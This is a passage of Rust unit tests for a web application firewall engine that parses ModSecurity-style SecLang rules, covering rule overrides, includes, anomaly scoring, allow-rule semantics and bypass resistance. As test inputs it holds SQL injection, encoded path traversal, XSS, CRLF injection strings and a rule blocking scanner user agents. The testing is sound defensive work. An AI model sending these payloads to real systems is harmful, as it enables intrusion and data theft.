            rules_files: vec![dir.join("base.conf")],
            ..WafConfig::default()
        };
        parse_seclang_directives(
            "SecRule ARGS \"@contains custom_override\" \"id:3001,deny\"\n",
            Some(&dir),
            &mut override_cfg,
        )
        .unwrap();
        let override_engine = WafEngine::compile(&override_cfg).unwrap();
        assert_eq!(override_engine.mode(), WafMode::DetectionOnly);
        assert_eq!(
            override_engine.rules.len(),
            1,
            "inline rule 3001 must override base.conf rule 3001 by ID without duplication"
        );
        let d_old =
            override_engine.inspect_request("GET", "/", Some("x=trigger"), &HeaderMap::new(), None);
        assert!(
            !d_old.detected,
            "overridden base rule pattern must not fire"
        );
        let d_new = override_engine.inspect_request(
            "GET",
            "/",
            Some("x=custom_override"),
            &HeaderMap::new(),
            None,
        );
        assert!(!d_new.blocked && d_new.detected);

        // Nested includes discovered by referenced_files()
        std::fs::write(
            dir.join("leaf.conf"),
            "SecRule ARGS \"@contains leaf\" \"id:3002,deny\"\n",
        )
        .unwrap();
        std::fs::write(dir.join("mid.conf"), "Include leaf.conf\n").unwrap();
        let ref_cfg = WafConfig {
            rules_files: vec![dir.join("mid.conf")],
            ..WafConfig::default()
        };
        let refs = ref_cfg.referenced_files();
        assert_eq!(refs.len(), 2, "expected mid.conf + leaf.conf: {refs:?}");
        ref_cfg.validate(None).unwrap();

        // Circular include rejected
        std::fs::write(dir.join("cyc_a.conf"), "Include cyc_b.conf\n").unwrap();
        std::fs::write(dir.join("cyc_b.conf"), "Include cyc_a.conf\n").unwrap();
        let mut cyc_cfg = WafConfig::default();
        assert!(parse_seclang_directives("Include cyc_a.conf", Some(&dir), &mut cyc_cfg).is_err());

        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn anomaly_scoring_deduplication_cross_phase_and_pass_action() {
        let cfg = WafConfig {
            mode: WafMode::On,
            anomaly_threshold: 5,
            inspect_body: true,
            rules: vec![
                WafRuleConfig {
                    id: 4001,
                    targets: vec![WafTarget::Uri],
                    pattern: "^/allow-me$".to_owned(),
                    case_insensitive: false,
                    negate: false,
                    action: WafAction::Pass,
                    status: None,
                    score: 0,
                    category: Some("allowlist".to_owned()),
                    msg: "allowlist".to_owned(),
                },
                WafRuleConfig {
                    id: 4002,
                    targets: vec![WafTarget::Uri, WafTarget::Query, WafTarget::Body],
                    pattern: "suspect_a".to_owned(),
                    case_insensitive: true,
                    negate: false,
                    action: WafAction::Deny,
                    status: None,
                    score: 3,
                    category: Some("custom".to_owned()),
                    msg: "suspect A".to_owned(),
                },
                WafRuleConfig {
                    id: 4003,
                    targets: vec![WafTarget::Body],
                    pattern: "suspect_b".to_owned(),
                    case_insensitive: true,
                    negate: false,
                    action: WafAction::Deny,
                    status: Some(422),
                    score: 3,
                    category: Some("custom".to_owned()),
                    msg: "suspect B".to_owned(),
                },
            ],
            ..WafConfig::default()
        };
        let engine = WafEngine::compile(&cfg).unwrap();

        // Same rule matching in URI AND Query must only score once (3 < 5 -> detected, not blocked).
        let p1 = engine.inspect_request(
            "POST",
            "/suspect_a",
            Some("q=suspect_a"),
            &HeaderMap::new(),
            None,
        );
        assert!(!p1.blocked && p1.detected && p1.total_score == 3);
        assert_eq!(p1.matched_rules.len(), 1);

        // Phase 2 body matching rule 4003 adds +3 -> total 6 >= 5 -> blocked with status 422!
        let p2 = engine.inspect_body("/suspect_a", None, b"payload suspect_a suspect_b", p1);
        assert!(p2.blocked && p2.status == 422 && p2.total_score == 6);
        assert_eq!(p2.matched_rules.len(), 2);

        // Pass action short-circuits Phase 1 AND Phase 2.
        let passed = engine.inspect_request(
            "POST",
            "/allow-me",
            Some("q=suspect_a"),
            &HeaderMap::new(),
            None,
        );
        assert!(passed.passed && !passed.blocked && !passed.detected && passed.total_score == 0);
        let p2_passed = engine.inspect_body("/allow-me", None, b"suspect_a suspect_b", passed);
        assert!(p2_passed.passed && !p2_passed.blocked && !p2_passed.detected);
    }

    #[test]
    fn exclude_paths_blocks_dot_segment_and_encoded_traversal_bypass() {
        let cfg = WafConfig {
            mode: WafMode::On,
            preset_owasp: true,
            inspect_body: true,
            exclude_paths: vec!["/xhttp/*".to_owned(), "/health".to_owned()],
            ..WafConfig::default()
        };
        let engine = WafEngine::compile(&cfg).unwrap();
        let ip: IpAddr = "203.0.113.9".parse().unwrap();

        // Legitimate excluded path still bypasses WAF.
        let clean = engine.inspect_request(
            "GET",
            "/xhttp/stream",
            Some("q=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(!clean.blocked && !clean.detected);

        // Traversal / backslash / NUL paths MUST NEVER match exclude_paths.
        for evil_path in [
            "/xhttp/../admin",
            "/xhttp/..",
            "/xhttp/%2e%2e/admin",
            "/xhttp/%2E%2e/admin",
            "/xhttp/%252e%252e/admin",
            "/xhttp/..%2fadmin",
            "/xhttp/%5c../admin",
            "/xhttp/foo%00bar",
            "/xhttp/..;/admin",
        ] {
            assert!(
                !engine.is_excluded(evil_path, Some(ip)),
                "path {evil_path:?} must NOT be excluded"
            );
            let d = engine.inspect_request(
                "GET",
                evil_path,
                Some("q=1+UNION+SELECT+1"),
                &HeaderMap::new(),
                Some(ip),
            );
            assert!(
                d.blocked,
                "traversal attempt under exclude_path must be blocked ({evil_path:?}): {d:?}"
            );
        }
    }

    #[test]
    fn pass_rule_overrides_builtin_owasp_same_target_cross_target_and_phase2() {
        // 1. Custom Pass on Query overrides built-in OWASP SQLi on Query AND skips Phase 2 body.
        let mut cfg = WafConfig {
            mode: WafMode::On,
            preset_owasp: true,
            inspect_body: true,
            ..WafConfig::default()
        };
        parse_seclang_directives(
            r#"
SecRule QUERY_STRING "@contains allow_token=secret" "id:5001,phase:1,allow"
SecRule REQUEST_HEADERS:X-Bypass "@streq trusted-internal" "id:5002,phase:1,allow"
"#,
            None,
            &mut cfg,
        )
        .unwrap();
        let engine = WafEngine::compile(&cfg).unwrap();

        // Same target (Query): matches both OWASP 942_100 (Deny) and 5001 (Pass) -> Pass wins!
        let p1 = engine.inspect_request(
            "POST",
            "/search",
            Some("q=1+UNION+SELECT+1&allow_token=secret"),
            &HeaderMap::new(),
            None,
        );
        assert!(p1.passed && !p1.blocked && !p1.detected, "{p1:?}");
        // Phase 2 body with SQLi is ALSO skipped because prior.passed is true!
        let p2 = engine.inspect_body("/search", None, b"1 UNION SELECT password FROM users", p1);
        assert!(p2.passed && !p2.blocked && !p2.detected, "{p2:?}");

        // Cross-target: Query triggers OWASP 942_100, Header X-Bypass triggers 5002 (Pass) -> Pass wins!
        let mut hdrs = HeaderMap::new();
        hdrs.insert("x-bypass", HeaderValue::from_static("trusted-internal"));
        let p1_hdr =
            engine.inspect_request("POST", "/search", Some("q=1+UNION+SELECT+1"), &hdrs, None);
        assert!(
            p1_hdr.passed && !p1_hdr.blocked && !p1_hdr.detected,
            "{p1_hdr:?}"
        );

        // Without the bypass token/header, OWASP still blocks normally.
        let blocked = engine.inspect_request(
            "GET",
            "/search",
            Some("q=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            None,
        );
        assert!(blocked.blocked && !blocked.passed);
    }

    #[test]
    fn per_header_target_matching_negated_absent_header_remove_range_and_multi_content_type() {
        let mut cfg = WafConfig {
            mode: WafMode::On,
            inspect_body: true,
            ..WafConfig::default()
        };
        let start = Instant::now();
        parse_seclang_directives(
            r#"
SecRuleRemoveById 100001-200000
SecRule REQUEST_HEADERS:Referer "@beginsWith https://evil" "id:6001,phase:1,deny,status:403"
SecRule REQUEST_HEADERS:X-Api-Key "!@streq topsecret" "id:6002,phase:1,deny,status:401"
SecRule REQUEST_BODY "@contains badbody" "id:6003,phase:2,deny"
"#,
            None,
            &mut cfg,
        )
        .unwrap();
        assert!(
            start.elapsed().as_millis() < 500,
            "100,000-ID SecRuleRemoveById range must be O(N log N)"
        );
        assert_eq!(cfg.exclude_rules.len(), 100_000);

        let engine = WafEngine::compile(&cfg).unwrap();

        // Missing X-Api-Key must trigger negated rule 6002 (not bypassed when header is absent!).
        let d_missing = engine.inspect_request("GET", "/api", None, &HeaderMap::new(), None);
        assert!(
            d_missing.blocked && d_missing.status == 401 && d_missing.matched_rules[0].id == 6002,
            "absent header must trigger negated rule: {d_missing:?}"
        );

        // Valid X-Api-Key + unrelated header containing https://evil must be ALLOWED.
        let mut ok_hdrs = HeaderMap::new();
        ok_hdrs.insert("x-api-key", HeaderValue::from_static("topsecret"));
        ok_hdrs.insert("x-other", HeaderValue::from_static("https://evil.example/"));
        let d_ok = engine.inspect_request("GET", "/api", None, &ok_hdrs, None);
        assert!(!d_ok.blocked && !d_ok.detected, "{d_ok:?}");

        // Matching Referer (evaluated directly without "referer: " prefix) must be BLOCKED by 6001.
        let mut evil_ref = ok_hdrs.clone();
        evil_ref.insert(
            header::REFERER,
            HeaderValue::from_static("https://evil.example/phish"),
        );
        let d_ref = engine.inspect_request("GET", "/api", None, &evil_ref, None);
        assert!(
            d_ref.blocked && d_ref.status == 403 && d_ref.matched_rules[0].id == 6001,
            "Referer @beginsWith must match header value directly: {d_ref:?}"
        );

        // Multiple Content-Type headers: non-inspectable first, inspectable second -> MUST inspect!
        let mut multi_ct = HeaderMap::new();
        multi_ct.append(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/octet-stream"),
        );
        multi_ct.append(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/json; charset=utf-8"),
        );
        assert!(engine.should_inspect_body(&Method::POST, &multi_ct, "/api", None));
    }

    #[test]
    fn pass2_waf_bypasses_false_positives_and_seclang_edge_cases() {
        let engine = owasp_engine();
        let ip: IpAddr = "203.0.113.55".parse().unwrap();

        // 1. OWASP false-positive fixes: GraphQL GET with %0A, Markdown tables, HTML entities,
        // pipe-delimited REST params, "JavaScript: The Good Parts", '"yes" and true', base64 cookies,
        // JSON '+' preservation.
        for (path, query) in [
            (
                "/graphql",
                Some("query=%7B%0A%20%20user%20%7B%20id%20%7D%0A%7D"),
            ),
            ("/items", Some("fields=name|id&limit=10")),
            ("/search", Some("q=JavaScript:+The+Good+Parts")),
            // Legitimate OAuth/login redirect URL with %2520 (double-encoded space) must pass!
            ("/login", Some("next=%2Fsearch%3Fq%3Dhello%2520world")),
        ] {
            let d = engine.inspect_request("GET", path, query, &HeaderMap::new(), Some(ip));
            assert!(
                !d.blocked && !d.detected,
                "false positive on {path} {query:?}: {d:?}"
            );
        }
        let mut json_hdrs = HeaderMap::new();
        json_hdrs.insert(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/json"),
        );
        json_hdrs.insert(
            header::COOKIE,
            HeaderValue::from_static("tok=abc+or+1=1+def==; id=123"),
        );
        let p1 = engine.inspect_request("POST", "/api/docs", None, &json_hdrs, Some(ip));
        assert!(!p1.blocked && !p1.detected, "cookie '+' corrupted: {p1:?}");
        let benign_json = br#"{"title":"JavaScript: The Good Parts","md":"| id | name | cat |\n|---|---|---|\n| 1 | a | b |","html":"&amp; id &nbsp; cat","expr":"a+or+1=1","quote":"She said \"yes\" and true friends agreed","code":"a || id; Backend | Python; `curl https://example.com`"}"#;
        let p2 = engine.inspect_body("/api/docs", Some(ip), benign_json, p1);
        assert!(
            !p2.blocked && !p2.detected,
            "false positive on legitimate JSON/Markdown/HTML body: {p2:?}"
        );

        // 2. Real attacks still blocked: raw CRLF, triple-encoding, `..;` matrix traversal,
        // javascript:alert(1), ' OR true--, RCE commands, form body `+` -> space SQLi.
        assert!(
            engine
                .inspect_request(
                    "GET",
                    "/bad\r\nX-Evil: 1",
                    None,
                    &HeaderMap::new(),
                    Some(ip)
                )
                .blocked
        );
        assert!(
            engine
                .inspect_request(
                    "GET",
                    "/%25252e%25252e%25252fetc/passwd",
                    None,
                    &HeaderMap::new(),
                    Some(ip),
                )
                .blocked
        );
        assert!(
            engine
                .inspect_request(
                    "GET",
                    "/x",
                    Some("q=%25253cscript%25253ealert(1)%25253c/script%25253e"),
                    &HeaderMap::new(),
                    Some(ip),
                )
                .blocked,
            "triple-encoded XSS must still block"
        );
        assert!(
            engine
                .inspect_request(
                    "GET",
                    "/public/..;/admin",
                    None,
                    &HeaderMap::new(),
                    Some(ip)
                )
                .blocked
        );
        assert!(
            engine
                .inspect_request(
                    "GET",
                    "/x",
                    Some("u=javascript:alert(1)"),
                    &HeaderMap::new(),
                    Some(ip),
                )
                .blocked
        );
        assert!(
            engine
                .inspect_request(
                    "GET",
                    "/x",
                    Some("u=admin'+OR+true--"),
                    &HeaderMap::new(),
                    Some(ip),
                )
                .blocked
        );
        let mut form_hdrs = HeaderMap::new();
        form_hdrs.insert(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/x-www-form-urlencoded"),
        );
        let fp1 = engine.inspect_request("POST", "/login", None, &form_hdrs, Some(ip));
        let fp2 = engine.inspect_body("/login", Some(ip), b"user=1+UNION+SELECT+1", fp1);
        assert!(fp2.blocked, "form-urlencoded '+' SQLi must block: {fp2:?}");

        // 3. Negated Pass cannot be bypassed by percent-encoding one char (`/%61dmin`) or
        // by sending two headers (one clean, one evil).
        let mut neg_cfg = WafConfig {
            mode: WafMode::On,
            preset_owasp: true,
            ..WafConfig::default()
        };
        parse_seclang_directives(
            r#"
SecRule REQUEST_FILENAME "!@contains /admin" "id:7001,phase:1,allow"
SecRule REQUEST_HEADERS:X-Custom "!@contains evil" "id:7002,phase:1,allow"
"#,
            None,
            &mut neg_cfg,
        )
        .unwrap();
        let neg_engine = WafEngine::compile(&neg_cfg).unwrap();
        let mut two_hdrs = HeaderMap::new();
        two_hdrs.append("x-custom", HeaderValue::from_static("clean"));
        two_hdrs.append("x-custom", HeaderValue::from_static("very-evil"));
        let d_bypass = neg_engine.inspect_request(
            "GET",
            "/%61dmin",
            Some("q=1+UNION+SELECT+1"),
            &two_hdrs,
            Some(ip),
        );
        assert!(
            d_bypass.blocked && !d_bypass.passed,
            "negated Pass must NOT fire on raw /%61dmin or first clean header: {d_bypass:?}"
        );

        // 4. SecLang fixes: t:none resets t:lowercase, unsupported transforms rejected,
        // continuation skips `# comment` lines & respects even `\\`, REQUEST_URI matches query,
        // mid-path `*` in exclude_paths rejected.
        let mut sec_cfg = WafConfig::default();
        parse_seclang_directives(
            r#"
SecRule REQUEST_URI "@contains secret=1" \
# comment inside continuation must be skipped
    "id:7101,phase:1,deny,t:lowercase,t:none"
"#,
            None,
            &mut sec_cfg,
        )
        .unwrap();
        assert!(
            !sec_cfg.rules[0].case_insensitive,
            "t:none must reset t:lowercase"
        );
        let sec_engine = WafEngine::compile(&sec_cfg).unwrap();
        assert!(
            sec_engine
                .inspect_request("GET", "/ok", Some("secret=1"), &HeaderMap::new(), None)
                .blocked,
            "REQUEST_URI must inspect query string too"
        );
        assert!(
            !sec_engine
                .inspect_request("GET", "/ok", Some("SECRET=1"), &HeaderMap::new(), None)
                .blocked,
            "t:none must enforce case sensitivity"
        );
        assert!(
            parse_seclang_directives(
                "SecRule ARGS \"@contains x\" \"id:7102,deny,t:htmlEntityDecode\"",
                None,
                &mut WafConfig::default(),
            )
            .is_err(),
            "unsupported t:htmlEntityDecode must error"
        );
        assert!(
            parse_seclang_directives(
                "SecRule REQUEST_HEADERS:Host \"@contains x\" \"id:7103,deny,t:urlDecode\"",
                None,
                &mut WafConfig::default(),
            )
            .is_err(),
            "t:urlDecode on non-decoded header target must error"
        );
        let bad_excl = WafConfig {
            exclude_paths: vec!["/api/*/health".to_owned()],
            ..WafConfig::default()
        };
        assert!(
            bad_excl.validate(None).is_err(),
            "mid-path '*' must fail validation"
        );
    }

    #[test]
    fn seclang_pass_is_non_disruptive_process_partial_default_and_pm_t_none_case_insensitive() {
        // HIGH-12: Default body_limit_action is ProcessPartial and SecLang ProcessPartial maps to it.
        assert_eq!(
            WafConfig::default().body_limit_action,
            WafBodyLimitAction::ProcessPartial
        );
        let mut pp_cfg = WafConfig {
            body_limit_action: WafBodyLimitAction::Reject,
            ..WafConfig::default()
        };
        parse_seclang_directives(
            "SecRequestBodyLimitAction ProcessPartial",
            None,
            &mut pp_cfg,
        )
        .unwrap();
        assert_eq!(pp_cfg.body_limit_action, WafBodyLimitAction::ProcessPartial);

        // HIGH-11: SecLang `pass` + `log` / `pass` + `nolog` must NEVER bypass OWASP `Deny` rules.
        let mut cfg = WafConfig {
            mode: WafMode::On,
            preset_owasp: true,
            inspect_body: true,
            ..WafConfig::default()
        };
        parse_seclang_directives(
            r#"
SecRule REQUEST_METHOD "@streq POST" "id:8001,phase:1,pass,log,msg:'Audit POST'"
SecRule REQUEST_URI "@beginsWith /" "id:8002,phase:1,pass,nolog"
"#,
            None,
            &mut cfg,
        )
        .unwrap();
        assert_eq!(cfg.rules[0].action, WafAction::Log);
        assert_eq!(cfg.rules[1].action, WafAction::Continue);
        let engine = WafEngine::compile(&cfg).unwrap();

        let p1 = engine.inspect_request(
            "POST",
            "/search",
            Some("q=1+UNION+SELECT+1+FROM+users"),
            &HeaderMap::new(),
            None,
        );
        assert!(
            p1.blocked && !p1.passed,
            "SecLang pass must not bypass OWASP Deny rules: {p1:?}"
        );
        assert!(
            p1.matched_rules.iter().any(|m| m.id == 8001),
            "pass,log rule should still be recorded in matched_rules"
        );
        assert!(
            !p1.matched_rules.iter().any(|m| m.id == 8002),
            "pass,nolog rule should continue silently without adding to matched_rules"
        );

        // Benign POST with pass,nolog and pass,log still allowed and proceeds to Phase 2 body check.
        let clean_p1 = engine.inspect_request("POST", "/submit", None, &HeaderMap::new(), None);
        assert!(!clean_p1.blocked && !clean_p1.passed);
        let sqli_p2 = engine.inspect_body(
            "/submit",
            None,
            b"1 UNION SELECT password FROM users",
            clean_p1,
        );
        assert!(
            sqli_p2.blocked && !sqli_p2.passed,
            "SecLang pass in Phase 1 must NOT skip Phase 2 body inspection: {sqli_p2:?}"
        );

        // MED-16: `@pm` with `t:none` remains case-insensitive.
        let mut pm_cfg = WafConfig::default();
        parse_seclang_directives(
            r#"SecRule REQUEST_HEADERS:User-Agent "@pm sqlmap nikto" "id:8003,phase:1,t:none,deny""#,
            None,
            &mut pm_cfg,
        )
        .unwrap();
        let pm_engine = WafEngine::compile(&pm_cfg).unwrap();
        let mut hdrs = HeaderMap::new();
        hdrs.insert(header::USER_AGENT, HeaderValue::from_static("SQLMap/1.8"));
        assert!(
            pm_engine
                .inspect_request("GET", "/", None, &hdrs, None)
                .blocked,
            "@pm with t:none must remain case-insensitive"
        );
    }

    #[test]
    fn json_round_trip_preserves_unoverridden_rules_files_scalars_and_phase2_pass_overrides_phase1()
    {
        // M-35: WafConfig referencing external rules_files without explicit mode/inspect_body
        // must NOT serialize implicit defaults that would override SecRuleEngine DetectionOnly
        // and SecRequestBodyAccess On after serde_json round-trip.
        let dir = std::env::temp_dir().join(format!(
            "raddy-waf-m35-m36-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .subsec_nanos()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        let rules_path = dir.join("external_body_detect.conf");
        std::fs::write(
            &rules_path,
            r#"
SecRuleEngine DetectionOnly
SecRequestBodyAccess On
SecRequestBodyLimit 32768
SecRequestBodyLimitAction Reject
SecRule REQUEST_BODY "@contains body_attack_payload" "id:9101,phase:2,deny"
"#,
        )
        .unwrap();

        let cfg = WafConfig {
            rules_files: vec![rules_path.clone()],
            ..WafConfig::default()
        };
        let serialized = serde_json::to_string(&cfg).unwrap();
        assert!(
            !serialized.contains("\"mode\""),
            "unoverridden default mode must be omitted: {serialized}"
        );
        assert!(
            !serialized.contains("\"inspect_body\""),
            "unoverridden default inspect_body must be omitted: {serialized}"
        );
        let roundtripped: WafConfig = serde_json::from_str(&serialized).unwrap();
        let engine = WafEngine::compile(&roundtripped).unwrap();
        assert_eq!(engine.mode(), WafMode::DetectionOnly);
        assert!(engine.inspect_body_enabled());
        assert_eq!(engine.max_body_bytes(), 32768);
        assert_eq!(engine.body_limit_action(), WafBodyLimitAction::Reject);
        assert!(!engine.has_phase2_pass_rules());

        let p1 = engine.inspect_request("POST", "/submit", None, &HeaderMap::new(), None);
        let p2 = engine.inspect_body("/submit", None, b"test body_attack_payload here", p1);
        assert!(
            !p2.blocked && p2.detected,
            "SecRuleEngine DetectionOnly + SecRequestBodyAccess On must survive JSON round-trip: {p2:?}"
        );

        let _ = std::fs::remove_dir_all(&dir);

        // M-36 / Contract A: Phase 2 WafAction::Pass rule on REQUEST_BODY / ARGS_POST overrides Phase 1 block.
        let mut p2_pass_cfg = WafConfig {
            mode: WafMode::On,
            preset_owasp: true,
            inspect_body: true,
            ..WafConfig::default()
        };
        parse_seclang_directives(
            r#"SecRule REQUEST_BODY "@contains signed_webhook_allow=1" "id:9201,phase:2,allow""#,
            None,
            &mut p2_pass_cfg,
        )
        .unwrap();
        let p2_engine = WafEngine::compile(&p2_pass_cfg).unwrap();
        assert!(p2_engine.has_phase2_pass_rules());

        // Phase 1 triggers OWASP SQLi block on query string (`decision.blocked == true`).
        let phase1_blocked = p2_engine.inspect_request(
            "POST",
            "/webhook",
            Some("q=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            None,
        );
        assert!(phase1_blocked.blocked && !phase1_blocked.passed);

        // Non-matching body keeps Phase 1 block intact.
        let still_blocked =
            p2_engine.inspect_body("/webhook", None, b"ordinary_body=1", phase1_blocked.clone());
        assert!(still_blocked.blocked && !still_blocked.passed);

        // Matching Phase 2 allow rule clears Phase 1 block and sets `passed == true`.
        let allowed = p2_engine.inspect_body(
            "/webhook",
            None,
            b"event=push&signed_webhook_allow=1",
            phase1_blocked,
        );
        assert!(
            allowed.passed && !allowed.blocked && !allowed.detected && allowed.total_score == 0,
            "Phase 2 Pass rule must clear Phase 1 block: {allowed:?}"
        );
    }
}
